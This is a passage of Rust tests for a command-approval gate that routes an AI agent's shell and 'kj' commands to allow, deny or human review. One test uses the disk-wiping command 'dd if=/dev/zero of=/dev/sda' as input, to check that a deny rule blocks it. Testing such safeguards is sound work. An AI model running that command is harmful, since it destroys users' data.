        seed_cwd(&d.kernel_db, ctx_id, "/original/dir");
        let caller = caller_with_context(ctx_id);

        let outcome = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;
        assert_eq!(outcome.verdict, GateVerdict::Pending);
        let request_id = outcome.ask.expect("an escalated ask has a row").request_id;

        assert_eq!(
            ask_cwd(&d.kernel_db, &request_id).as_deref(),
            Some("/original/dir"),
            "the ask must carry the directory it was raised in, on its own row"
        );
    }

    #[tokio::test]
    async fn redemption_returns_the_cwd_captured_at_ask_time_even_after_it_moved() {
        let d = gate_dispatcher().await;
        let ctx_id = crate::kj::test_helpers::register_rooted_context(&d, Some("pin-redeem"), kaijutsu_types::PrincipalId::new());
        seed_cwd(&d.kernel_db, ctx_id, "/original/dir");
        let caller = caller_with_context(ctx_id);

        let first = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;
        assert_eq!(first.verdict, GateVerdict::Pending);
        let request_id = pending_id(&d);

        // The context moves BEFORE the human answers — exactly the race
        // this pin exists to close.
        seed_cwd(&d.kernel_db, ctx_id, "/moved/dir");
        answer(&d, &request_id, true);

        let second = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;
        assert_eq!(second.verdict, GateVerdict::Allowed);
        assert_eq!(
            second.cwd,
            ShellCwd::Captured(Some(PathBuf::from("/original/dir"))),
            "a redeemed approval must run in the directory it was ASKED about, not \
             wherever the context's cwd has since moved to"
        );
    }

    #[tokio::test]
    async fn the_recorded_cwd_survives_its_own_redemption() {
        let d = gate_dispatcher().await;
        let ctx_id = crate::kj::test_helpers::register_rooted_context(&d, Some("cwd-survives"), kaijutsu_types::PrincipalId::new());
        seed_cwd(&d.kernel_db, ctx_id, "/original/dir");
        let caller = caller_with_context(ctx_id);

        run_gate(d.kernel(), &caller, cc_spec("kaijutsu-chan"), d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config())
            .await;
        let request_id = pending_id(&d);
        answer(&d, &request_id, true);

        let redeemed = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;
        assert_eq!(redeemed.verdict, GateVerdict::Allowed);

        assert_eq!(
            ask_cwd(&d.kernel_db, &request_id).as_deref(),
            Some("/original/dir"),
            "the row still records what was asked after the answer was spent"
        );
    }

    /// An ask requires a context so its reviewer can be resolved durably.
    #[tokio::test]
    async fn a_caller_with_no_context_id_cannot_record_an_ask() {
        let d = gate_dispatcher().await;
        let mut caller = test_caller();
        caller.inv.context_id = None;

        let outcome = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;
        assert_eq!(outcome.verdict, GateVerdict::Unavailable);
        assert!(outcome.reason.contains("require a context"), "{}", outcome.reason);
        assert!(outcome.ask.is_none());
        assert!(d.kernel_db.lock().list_pending_asks().unwrap().is_empty());
    }

    #[tokio::test]
    async fn pending_reason_selects_on_whether_the_ask_can_execute() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);

        let mut executing = cc_spec("kaijutsu-chan");
        executing.exec_source = Some("echo hi".into());
        let executing_outcome =
            run_gate(d.kernel(), &caller, executing, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;
        assert_eq!(executing_outcome.verdict, GateVerdict::Pending);
        assert_eq!(
            executing_outcome.reason, PENDING_REASON_EXECUTES,
            "an ask with exec_source: Some must get the executing text"
        );

        let retry_outcome = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;
        assert_eq!(retry_outcome.verdict, GateVerdict::Pending);
        assert_eq!(
            retry_outcome.reason, PENDING_REASON_RETRY,
            "an ask with exec_source: None must get the retry text"
        );
        assert_ne!(PENDING_REASON_EXECUTES, PENDING_REASON_RETRY);
    }

    #[tokio::test]
    async fn an_escalating_shell_ask_records_the_free_variable_env_snapshot() {
        let d = gate_dispatcher().await;
        let ctx_id =
            crate::kj::test_helpers::register_rooted_context(&d, Some("env-snapshot"), kaijutsu_types::PrincipalId::new());
        d.kernel_db.lock().set_context_env(ctx_id, "FOO", "bar").unwrap();
        let caller = caller_with_context(ctx_id);

        let spec = crate::kj::shell_gate::build_shell_gate_spec("echo ${FOO}").unwrap();
        let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending);
        let request_id = outcome.ask.expect("an escalated ask has a row").request_id;

        let env = d.kernel_db.lock().ask_env(&request_id).unwrap();
        assert_eq!(env.len(), 2, "the one free variable, FOO, and the PATH names are looked up on: {env:?}");
        assert_eq!(env[1].name, "PATH");
        assert_eq!(env[0].name, "FOO");
        assert_eq!(env[0].value.as_deref(), Some("bar"));

        let row = {
            let db = d.kernel_db.lock();
            approval_ledger::ask::get_approval(db.conn_for_ledger(), &request_id)
                .unwrap()
                .unwrap()
        };
        assert!(
            row.description.contains("FOO=\"bar\""),
            "the human-facing description must show the value an approval runs with: {}",
            row.description
        );
    }

    /// The hook origin is where every production shell ask comes from once
    /// hooks are installed, so it must snapshot too. Falsified by the hook
    /// gate passing `planned: Vec::new()` for a shell-shaped call.
    #[tokio::test]
    async fn an_escalating_hook_ask_on_a_shell_call_records_the_env_snapshot() {
        let d = gate_dispatcher().await;
        let ctx_id =
            crate::kj::test_helpers::register_rooted_context(&d, Some("hook-env-snapshot"), kaijutsu_types::PrincipalId::new());
        d.kernel_db.lock().set_context_env(ctx_id, "FOO", "bar").unwrap();
        let caller = caller_with_context(ctx_id);

        let params = crate::mcp::types::KernelCallParams {
            instance: crate::mcp::types::InstanceId::new("builtin.shell"),
            tool: "shell".to_string(),
            arguments: serde_json::json!({ "command": "echo ${FOO}" }),
        };
        let spec = crate::kj::hook_gate::build_hook_gate_spec("h", "hooked".into(), &params);
        let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending);
        let request_id = outcome.ask.expect("an escalated ask has a row").request_id;

        let env = d.kernel_db.lock().ask_env(&request_id).unwrap();
        assert_eq!(env.len(), 2, "FOO is the one free variable, and PATH is recorded beside it: {env:?}");
        assert_eq!(env[1].name, "PATH");
        assert_eq!(env[0].value.as_deref(), Some("bar"));
        let row = {
            let db = d.kernel_db.lock();
            approval_ledger::ask::get_approval(db.conn_for_ledger(), &request_id)
                .unwrap()
                .unwrap()
        };
        assert_eq!(row.exec_source.as_deref(), Some("echo ${FOO}"));
        assert!(row.description.contains("FOO=\"bar\""), "{}", row.description);
    }

    /// Free variables do not make a contextless ask routable.
    #[tokio::test]
    async fn a_caller_with_no_context_id_records_no_env() {
        let d = gate_dispatcher().await;
        let mut caller = test_caller();
        caller.inv.context_id = None;

        let spec = crate::kj::shell_gate::build_shell_gate_spec("echo ${FOO}").unwrap();
        let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;
        assert_eq!(outcome.verdict, GateVerdict::Unavailable);
        assert!(outcome.ask.is_none());
        assert!(d.kernel_db.lock().list_pending_asks().unwrap().is_empty());
    }

    // ── The gate policy evaluator (`kj/gate_policy.rs`) ─────────────────

    fn auto_reason(db: &Arc<parking_lot::Mutex<KernelDb>>, request_id: &str) -> Option<String> {
        let db = db.lock();
        approval_ledger::ask::get_approval(db.conn_for_ledger(), request_id)
            .unwrap()
            .expect("the ask row exists")
            .auto_reason
    }

    #[tokio::test]
    async fn a_read_only_shell_program_auto_allows_with_a_row_naming_the_builtin_layer() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let spec = crate::kj::shell_gate::build_shell_gate_spec("kj block list").unwrap();
        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;

        assert!(outcome.allowed(), "{}", outcome.reason);
        assert_eq!(outcome.verdict, GateVerdict::Allowed);
        assert!(
            outcome.reason.contains("builtin allows kj block list"),
            "the reason must name the layer and key: {}",
            outcome.reason
        );
        let ask = outcome.ask.as_ref().expect("an auto-allow leaves a durable row");
        assert_eq!(
            auto_reason(&d.kernel_db, &ask.request_id).as_deref(),
            Some(outcome.reason.as_str()),
            "the row carries the same reason the caller saw"
        );
        assert!(
            d.kernel_db.lock().list_pending_asks().unwrap().is_empty(),
            "nothing was left for a human"
        );
    }

    #[tokio::test]
    async fn a_user_deny_rule_outranks_the_builtin_allow() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let spec = crate::kj::shell_gate::build_shell_gate_spec("kj block list").unwrap();
        let digest = statement_digest(Origin::ShellGate, &spec.statements[0].rendered);
        seed_deny_rule(&d.kernel_db, &digest, &spec.authorized_label);

        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;

        assert_eq!(outcome.verdict, GateVerdict::Denied, "{}", outcome.reason);
        assert!(
            outcome.reason.contains("user rule denies"),
            "the reason must name the winning layer: {}",
            outcome.reason
        );
    }

    /// The origin boundary: a `KjVerb` ask carries no plan, so the builtin
    /// layer has nothing to classify even when the rendered text would read
    /// as a read-only kj call. It meets the user-rule layer only.
    #[tokio::test]
    async fn a_kj_verb_ask_never_meets_the_builtin_layer() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let mut spec = cc_spec("kaijutsu-chan");
        spec.statements[0].rendered = "kj block list".into();
        spec.statements[0].vars.clear();

        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;

        assert_eq!(outcome.verdict, GateVerdict::Pending, "{}", outcome.reason);
    }

    /// Both stacks consult one evaluator: a hook `Ask` on a shell call whose
    /// program is read-only throughout auto-allows the same way the shell
    /// gate does, keyed on the whole program.
    #[tokio::test]
    async fn a_hook_ask_on_a_read_only_shell_call_auto_allows() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let params = crate::mcp::types::KernelCallParams {
            instance: crate::mcp::types::InstanceId::new("builtin.shell"),
            tool: "shell".into(),
            arguments: serde_json::json!({ "command": "kj block list; kj ledger list" }),
        };
        let spec = crate::kj::hook_gate::build_hook_gate_spec("risk-advisory", "d".into(), &params);

        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;

        assert!(outcome.allowed(), "{}", outcome.reason);
        assert!(
            outcome.reason.contains("builtin allows kj block list")
                && outcome.reason.contains("builtin allows kj ledger"),
            "{}",
            outcome.reason
        );
    }

    // ── The config layers ───────────────────────────────────────────

    fn gate_config(text: &str) -> crate::kj::gate_policy::GateConfigLoad {
        Ok(crate::kj::gate_policy::GateConfig::parse(text).expect("test config parses"))
    }

    /// A deny-tier key refuses inside `run_gate` with a durable row naming
    /// the layer and key.
    #[tokio::test]
    async fn a_config_deny_refuses_the_shell_gate_with_a_row() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let spec = crate::kj::shell_gate::build_shell_gate_spec("dd if=/dev/zero of=/dev/sda").unwrap();
        let config = gate_config("[global]\ndeny = [\"dd\"]\n");
        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Denied, "{}", outcome.reason);
        assert!(outcome.reason.contains("global config denies dd"), "{}", outcome.reason);
        let ask = outcome.ask.as_ref().expect("an auto-deny leaves a durable row");
        assert_eq!(ask.status, AskStatus::Denied);
    }

    #[tokio::test]
    async fn a_policy_decision_commits_with_its_ask_row() {
        for (config, verdict, status) in [
            ("[global]\nallow = [\"mkdir\"]\n", GateVerdict::Allowed, ApprovalStatus::Allowed),
            ("[global]\ndeny = [\"mkdir\"]\n", GateVerdict::Denied, ApprovalStatus::Denied),
        ] {
            let d = gate_dispatcher().await;
            let caller = registered_caller(&d);
            let spec = crate::kj::shell_gate::build_shell_gate_spec("mkdir made").unwrap();
            let seen = std::rc::Rc::new(std::cell::RefCell::new(Vec::new()));
            let record = seen.clone();
            ASK_COMMITTED.with(|seam| *seam.borrow_mut() = Some(Box::new(move |db: &KernelDb, request_id: &str| {
                let conn = db.conn_for_ledger();
                let row = approval_ledger::ask::get_approval(conn, request_id).unwrap().expect("the ask row");
                let pending = approval_ledger::ask::list_pending(conn).unwrap().len();
                let reviewer = row.reviewer_id.clone().expect("new asks snapshot a reviewer");
                let answer = approval_ledger::decide::decide(conn, request_id, approval_ledger::decide::DecideInput {
                    allow: status != ApprovalStatus::Allowed,
                    decided_by: Some(approval_ledger::decide::Answerer { principal: &reviewer, context: None }),
                    decided_option: Some("allow_once"),
                    remember_scope: None,
                    auto_reason: None,
                });
                record.borrow_mut().push((row.status, pending, answer.map(|row| row.status).map_err(|e| e.to_string())));
            })));
            let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &gate_config(config)).await;
            ASK_COMMITTED.with(|seam| *seam.borrow_mut() = None);

            let seen = seen.borrow();
            assert_eq!(seen.len(), 1, "one ask row commits: {seen:?}");
            let (seen_status, pending, answer) = &seen[0];
            assert_eq!((*seen_status, *pending), (status, 0), "the row is already decided when it becomes visible");
            assert!(answer.as_ref().is_err_and(|e| e.contains("already reached terminal status")),
                "the reviewer's answer is a late one: {answer:?}");
            assert_eq!(outcome.verdict, verdict, "{}", outcome.reason);
            let ask = outcome.ask.as_ref().expect("a policy decision leaves a durable row");
            assert_eq!(d.kernel_db.lock().get_approval(&ask.request_id).unwrap().unwrap().status, status);
        }
    }

    /// An ask-tier key is firm: the builtin layer would allow `kj block
    /// list`, and the config's ask outranks it, so a human is asked.
    #[tokio::test]
    async fn a_config_ask_escalates_a_statement_the_builtin_layer_would_allow() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let spec = crate::kj::shell_gate::build_shell_gate_spec("kj block list").unwrap();
        let config = gate_config("[global]\nask = [\"kj block list\"]\n");
        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending, "{}", outcome.reason);
    }

    /// Top wins: a human's allow rule on the exact statement outranks a
    /// config deny on its key.
    #[tokio::test]
    async fn a_user_allow_rule_outranks_a_config_deny() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let source = "dd if=/dev/zero of=/tmp/scratch";
        let config = gate_config("[global]\ndeny = [\"dd\"]\n");

        // First attempt: refused by config. Then a human allows the exact
        // statement and remembers it.
        let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
        let digest = statement_digest(Origin::ShellGate, &spec.statements[0].rendered);
        let label = spec.authorized_label.clone();
        seed_allow_rule(&d.kernel_db, &digest, &label);

        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Allowed, "{}", outcome.reason);
        assert!(outcome.reason.contains("user rule allows"), "{}", outcome.reason);
    }

    #[tokio::test]
    async fn a_learned_board_family_does_not_authorize_a_ping() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        seed_family_allow(&d.kernel_db, &["kj board post", "kj board reply"]);
        let config = "[global]\ndeny = ['kj ping']\n";
        for source in ["kj board post . --title Ready", "kj board reply './ready'"] {
            let plain = verdict_of(&d, &caller, &format!("{source} text"), config).await;
            assert_eq!(plain.verdict, GateVerdict::Allowed, "{}", plain.reason);
            let ping = verdict_of(&d, &caller, &format!("{source} --ping desk text"), config).await;
            assert_eq!(ping.verdict, GateVerdict::Denied, "{}", ping.reason);
        }
    }

    #[tokio::test]
    async fn the_performer_layers_apply_to_the_calling_context_s_performer() {
        let d = gate_dispatcher().await;
        let principal = kaijutsu_types::PrincipalId::new();
        let context_id =
            crate::kj::test_helpers::register_rooted_context(&d, Some("performer-gate"), principal);
        crate::kj::test_helpers::perform_with_rc_dir(&d, context_id, "explorer");
        let performer = d.kernel_db.lock().get_context(context_id).unwrap().unwrap().performer.unwrap();
        let name = d.kernel_db.lock().get_character(performer).unwrap().unwrap().name;
        let caller = crate::kj::test_helpers::caller_with_context(context_id);
        let config = gate_config(&format!(
            "[global]\nallow = [\"kj context create\", \"kj fork\"]\n[rc.explorer]\ndeny = [\"kj context create\"]\n\
             [character.{name}]\ndeny = [\"kj fork\"]\n",
        ));

        let spec = crate::kj::shell_gate::build_shell_gate_spec("kj context create coder --name x").unwrap();
        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Denied, "{}", outcome.reason);
        assert!(outcome.reason.contains("rc config (explorer) denies"), "{}", outcome.reason);
        let spec = crate::kj::shell_gate::build_shell_gate_spec("kj fork --name lane").unwrap();
        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Denied, "{}", outcome.reason);
        assert!(outcome.reason.contains(&format!("character config ({name}) denies")), "{}", outcome.reason);

        // Another context, performed by another character, gets the global allow.
        let other = registered_caller(&d);
        crate::kj::test_helpers::give_character(&d, &other);
        for source in ["kj context create coder --name x", "kj fork --name lane"] {
            let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
            let outcome =
                run_gate(d.kernel(), &other, spec, d.kernel.ledger_flows(), &config).await;
            assert_eq!(outcome.verdict, GateVerdict::Allowed, "{source}: {}", outcome.reason);
        }
    }

    /// The argv `kaijutsu-mcp` sends to bind a Claude Code session from a
    /// root console: the agent, its session id, the client's cwd and host.
    const MCP_SESSION_ARGV: &str = "kj session attach --agent claude-code --session s-0001 --cwd /app --host ember";

    /// The MCP hub of `root`, labeled `mcp/<name>`, with the sheet pointing
    /// at it as `ensure_mcp_hub` leaves it.
    fn mcp_hub(d: &crate::kj::KjDispatcher, root: kaijutsu_types::PrincipalId, name: &str) -> kaijutsu_types::ContextId {
        let hub = crate::kj::test_helpers::register_context(d, Some(&format!("mcp/{name}")), None, root);
        d.kernel_db.lock().set_character_mcp_hub_ctx(root, Some(hub)).unwrap();
        hub
    }

    /// A caller in `context`, acting as the connection's character
    /// `claude`, which has no model and runs the `mcp` directory.
    fn mcp_connection(d: &crate::kj::KjDispatcher, context: kaijutsu_types::ContextId) -> KjCaller {
        let caller = crate::kj::test_helpers::caller_with_context(context);
        d.kernel_db.lock().insert_character(&crate::kernel_db::CharacterRow {
            rc_dir: Some("mcp".into()),
            ..character_row(caller.inv.actor_id, "claude")
        }).unwrap();
        caller
    }

    /// A top-level session attach from the lineage root's console raises no
    /// ask, with or without a named performer. From an actor of the console,
    /// with `--subagent`, with an argument in a variable, or with no hub on
    /// the root's sheet, the ordinary layers decide and ask.
    ///
    /// Falsified by dropping the rule, by skipping the console check, or by
    /// letting it cover a subagent attach.
    #[tokio::test]
    async fn an_mcp_session_attach_from_the_root_console_raises_no_ask() {
        let d = gate_dispatcher().await;
        let console = crate::kj::test_helpers::register_root_context(&d);
        let ann = crate::kj::test_helpers::test_reviewer_principal();
        mcp_hub(&d, ann, "ann");
        let caller = mcp_connection(&d, console);
        let config = gate_config(crate::config_seed::DEFAULT_GATE_CONFIG);
        let named = format!("{MCP_SESSION_ARGV} --character claude");
        for source in [MCP_SESSION_ARGV, named.as_str()] {
            let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
            let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
            assert_eq!(outcome.verdict, GateVerdict::Allowed, "{source}: {}", outcome.reason);
            assert!(
                outcome.reason.contains("builtin allows kj session attach from the lineage root's console, under mcp/ann"),
                "{source}: {}",
                outcome.reason
            );
        }
        let lane = crate::kj::test_helpers::register_rooted_context(&d, Some("lane"), kaijutsu_types::PrincipalId::new());
        let in_lane = crate::kj::test_helpers::caller_with_context(lane);
        let spec = crate::kj::shell_gate::build_shell_gate_spec(MCP_SESSION_ARGV).unwrap();
        let outcome = run_gate(d.kernel(), &in_lane, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending, "from a kohai: {}", outcome.reason);
        for source in [
            format!("{MCP_SESSION_ARGV} --subagent a-1 --type Explore"),
            "kj session attach --agent claude-code --session $SID".to_string(),
        ] {
            let spec = crate::kj::shell_gate::build_shell_gate_spec(&source).unwrap();
            let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
            assert_eq!(outcome.verdict, GateVerdict::Pending, "{source}: {}", outcome.reason);
        }
        d.kernel_db.lock().set_character_mcp_hub_ctx(ann, None).unwrap();
        let spec = crate::kj::shell_gate::build_shell_gate_spec(MCP_SESSION_ARGV).unwrap();
        let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending, "no hub: {}", outcome.reason);
    }

    /// The bridge closes the context that mirrors its own session, or one of
    /// that session's subagents, with no ask. Any other archive is decided by
    /// the ordinary layers.
    ///
    /// Falsified by not reading whose session the target mirrors.
    #[tokio::test]
    async fn a_mirrored_session_archives_its_own_contexts_without_an_ask() {
        let d = gate_dispatcher().await;
        crate::kj::test_helpers::register_root_context(&d);
        let seat = |label: &str| crate::kj::test_helpers::register_rooted_context(&d, Some(label), kaijutsu_types::PrincipalId::new());
        let mirror = |label: &str, session: &str, subagent: &str| {
            let context = seat(label);
            d.kernel_db.lock().upsert_agent_session(&crate::kernel_db::AgentSessionRow {
                agent: "claude-code".into(),
                session_id: session.into(),
                subagent_id: subagent.into(),
                subagent_type: None,
                context_id: context,
                created_at: 5,
            }).unwrap();
            context
        };
        let session = mirror("mine", "s-1", "");
        let subagent = mirror("mine-sub", "s-1", "a-1");
        let other = mirror("theirs", "s-2", "");
        let plain = seat("plain");
        let config = gate_config(crate::config_seed::DEFAULT_GATE_CONFIG);
        let run = async |from: kaijutsu_types::ContextId, source: String| {
            let caller = crate::kj::test_helpers::caller_with_context(from);
            let spec = crate::kj::shell_gate::build_shell_gate_spec(&source).unwrap();
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await
        };
        let archive = |target: kaijutsu_types::ContextId| format!("kj context archive {} --confirm", target.to_hex());
        for (from, target) in [(session, session), (subagent, subagent), (session, subagent)] {
            let outcome = run(from, archive(target)).await;
            assert_eq!(outcome.verdict, GateVerdict::Allowed, "{}", outcome.reason);
            assert!(outcome.reason.contains("by the MCP bridge"), "{}", outcome.reason);
        }
        for (from, source) in [
            (subagent, archive(session)),
            (session, archive(other)),
            (session, archive(plain)),
            (plain, archive(plain)),
            (session, format!("kj context archive --children {}", session.to_hex())),
            (session, "kj context archive $TARGET".to_string()),
        ] {
            let outcome = run(from, source.clone()).await;
            assert_eq!(outcome.verdict, GateVerdict::Pending, "{source}: {}", outcome.reason);
        }
    }

    /// A `gate.toml` key on `kj session attach` decides before the MCP
    /// session rule: `[root]` reaches the root console it runs in, and
    /// `[global]` reaches every context.
    ///
    /// Falsified by checking the rule ahead of the config tables.
    #[tokio::test]
    async fn a_config_key_on_session_attach_decides_before_the_mcp_session_rule() {
        let d = gate_dispatcher().await;
        let console = crate::kj::test_helpers::register_root_context(&d);
        mcp_hub(&d, crate::kj::test_helpers::test_reviewer_principal(), "ann");
        let caller = mcp_connection(&d, console);
        for (text, verdict) in [
            ("[root]\nask = [\"kj session attach\"]\n", GateVerdict::Pending),
            ("[global]\ndeny = [\"kj session attach\"]\n", GateVerdict::Denied),
            ("[rc.coder]\ndeny = [\"kj session attach\"]\n", GateVerdict::Allowed),
        ] {
            let spec = crate::kj::shell_gate::build_shell_gate_spec(MCP_SESSION_ARGV).unwrap();
            let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &gate_config(text)).await;
            assert_eq!(outcome.verdict, verdict, "{text}: {}", outcome.reason);
        }
    }

    // ── The acts that always ask (`docs/character.md`, "Gate") ──

    /// `ann`'s root console, a console `con` performed by `banto` that
    /// answers to it, an ordinary lane, and a caller acting as `ann` in her
    /// root console.
    fn always_ask_fixture(d: &crate::kj::KjDispatcher) -> (KjCaller, kaijutsu_types::ContextId) {
        let console = crate::kj::test_helpers::register_root_context(d);
        let ann = crate::kj::test_helpers::test_reviewer_principal();
        let banto = banto(d);
        let con = crate::kj::test_helpers::register_context(d, Some("con"), Some(console), banto);
        let db = d.kernel_db.lock();
        db.write_context_character(con, banto, Some(console), None).unwrap();
        db.set_character_console_ctx(ann, Some(con)).unwrap();
        drop(db);
        crate::kj::test_helpers::register_rooted_context(d, Some("lane"), kaijutsu_types::PrincipalId::new());
        let mut caller = crate::kj::test_helpers::caller_with_context(console);
        caller.inv.principal_id = ann;
        caller.inv.actor_id = ann;
        caller.inv.reviewer_id = Some(ann);
        (caller, con)
    }

    /// The `banto` character, inserted unless it exists.
    fn banto(d: &crate::kj::KjDispatcher) -> kaijutsu_types::PrincipalId {
        let db = d.kernel_db.lock();
        if let Some(sheet) = db.get_character_by_name("banto").unwrap() {
            return sheet.principal_id;
        }
        let banto = kaijutsu_types::PrincipalId::new();
        db.insert_character(&crate::kernel_db::CharacterRow {
            rc_dir: Some("banto".into()),
            ..character_row(banto, "banto")
        }).unwrap();
        banto
    }

    async fn verdict_of(d: &crate::kj::KjDispatcher, caller: &KjCaller, source: &str, config: &str) -> GateOutcome {
        let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
        run_gate(d.kernel(), caller, spec, d.kernel.ledger_flows(), &gate_config(config)).await
    }

    #[tokio::test]
    async fn archiving_a_console_always_asks() {
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        for config in [
            "[root]\nallow = [\"kj context archive\"]\n",
            "[global]\nallow = [\"kj context archive\"]\n",
            "[root]\nuncovered = \"allow\"\n",
        ] {
            for source in ["kj context archive con --confirm", "kj context archive --children ann"] {
                let outcome = verdict_of(&d, &ann, source, config).await;
                assert_eq!(outcome.verdict, GateVerdict::Pending, "{config} {source}: {}", outcome.reason);
                cancel_pending(&d);
            }
            let lane = verdict_of(&d, &ann, "kj context archive lane --confirm", config).await;
            assert_eq!(lane.verdict, GateVerdict::Allowed, "an ordinary lane follows the layers: {config}: {}", lane.reason);
        }
        let denied = verdict_of(&d, &ann, "kj context archive con --confirm", "[root]\ndeny = [\"kj context archive\"]\n").await;
        assert_eq!(denied.verdict, GateVerdict::Denied, "{}", denied.reason);
    }

    #[tokio::test]
    async fn no_root_always_asks() {
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        let allow = "[root]\nallow = [\"kj character set\"]\n";
        let outcome = verdict_of(&d, &ann, "kj character set ann --no-root --rc kohai", allow).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending, "{}", outcome.reason);
        let id = pending_id(&d);
        let description = d.kernel_db.lock().get_approval(&id).unwrap().unwrap().description;
        assert!(description.contains("--no-root"), "{description}");
        cancel_pending(&d);
        let other = verdict_of(&d, &ann, "kj character set ann --rc person", allow).await;
        assert_eq!(other.verdict, GateVerdict::Allowed, "{}", other.reason);
        let denied = verdict_of(&d, &ann, "kj character set ann --no-root", "[global]\ndeny = [\"kj character set\"]\n").await;
        assert_eq!(denied.verdict, GateVerdict::Denied, "{}", denied.reason);
    }

    #[tokio::test]
    async fn an_unreadable_argument_to_either_act_asks() {
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        let allow = "[root]\nallow = [\"kj context archive\", \"kj character set\"]\n";
        for source in ["kj context archive $TARGET --confirm", "kj character set ann $FLAG", "kj context archive -- con"] {
            let outcome = verdict_of(&d, &ann, source, allow).await;
            assert_eq!(outcome.verdict, GateVerdict::Pending, "{source}: {}", outcome.reason);
            cancel_pending(&d);
        }
    }

    #[tokio::test]
    async fn a_learned_allow_does_not_skip_either_act() {
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        for source in ["kj context archive con --confirm", "kj character set ann --no-root --rc kohai"] {
            let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
            let digest = statement_digest(Origin::ShellGate, &spec.statements[0].rendered);
            seed_allow_rule(&d.kernel_db, &digest, &spec.authorized_label);
            let outcome = verdict_of(&d, &ann, source, "").await;
            assert_eq!(outcome.verdict, GateVerdict::Pending, "an exact rule: {source}: {}", outcome.reason);
            cancel_pending(&d);
        }
        seed_family_allow(&d.kernel_db, &["kj context archive", "kj character set"]);
        for source in ["kj context archive con", "kj character set ann --no-root"] {
            let outcome = verdict_of(&d, &ann, source, "").await;
            assert_eq!(outcome.verdict, GateVerdict::Pending, "a family rule: {source}: {}", outcome.reason);
            cancel_pending(&d);
        }
        let lane = verdict_of(&d, &ann, "kj context archive lane", "").await;
        assert_eq!(lane.verdict, GateVerdict::Allowed, "the family rule still covers a lane: {}", lane.reason);
    }

    #[tokio::test]
    async fn retiring_a_person_or_a_console_s_performer_always_asks() {
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        d.kernel_db.lock().insert_character(&crate::kernel_db::CharacterRow {
            rc_dir: Some("actor".into()),
            ..character_row(kaijutsu_types::PrincipalId::new(), "plain")
        }).unwrap();
        let allow = "[global]\nallow = [\"kj character retire\"]\n";
